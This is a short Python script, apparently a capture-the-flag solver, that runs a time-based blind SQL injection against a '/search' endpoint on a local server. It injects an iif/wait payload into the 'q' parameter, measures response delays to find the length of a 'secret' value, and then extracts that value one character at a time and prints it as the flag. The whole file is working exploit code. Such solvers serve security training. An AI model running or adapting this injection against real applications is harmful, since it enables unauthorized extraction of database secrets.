import string
import sys
import time
from urllib.parse import urlencode
from urllib.request import urlopen


DEFAULT_URL = "http://127.0.0.1:3004"
REQUEST_TIMEOUT = 10
DELAY_THRESHOLD = 0.15
ALPHABET = string.ascii_letters + string.digits + "{}_!@#$%^&*()-=+.,:?/"


def request_is_true(base_url, payload):
    query = urlencode({"q": payload})
    started = time.perf_counter()
    with urlopen(f"{base_url}/search?{query}", timeout=REQUEST_TIMEOUT) as response:
        response.read()
    return time.perf_counter() - started > DELAY_THRESHOLD


def condition_payload(condition):
    return f"' || iif((name='archive')*({condition}), wait(1), 'never') || '"


def find_flag_length(base_url):
    for length in range(1, 80):
        condition = f"length(secret)={length}"
        if request_is_true(base_url, condition_payload(condition)):
            return length
    raise SystemExit("could not determine flag length")


def extract_flag(base_url, length):
    flag = []
    for position in range(1, length + 1):
        for character in ALPHABET:
            condition = f"substr(secret,{position},1)='{character}'"
            if request_is_true(base_url, condition_payload(condition)):
                flag.append(character)
                break
        else:
            raise SystemExit(f"no candidate matched position {position}")
    return "".join(flag)


def main():
    base_url = (sys.argv[1] if len(sys.argv) > 1 else DEFAULT_URL).rstrip("/")
    length = find_flag_length(base_url)
    print(f"Flag: {extract_flag(base_url, length)}")


if __name__ == "__main__":
    main()
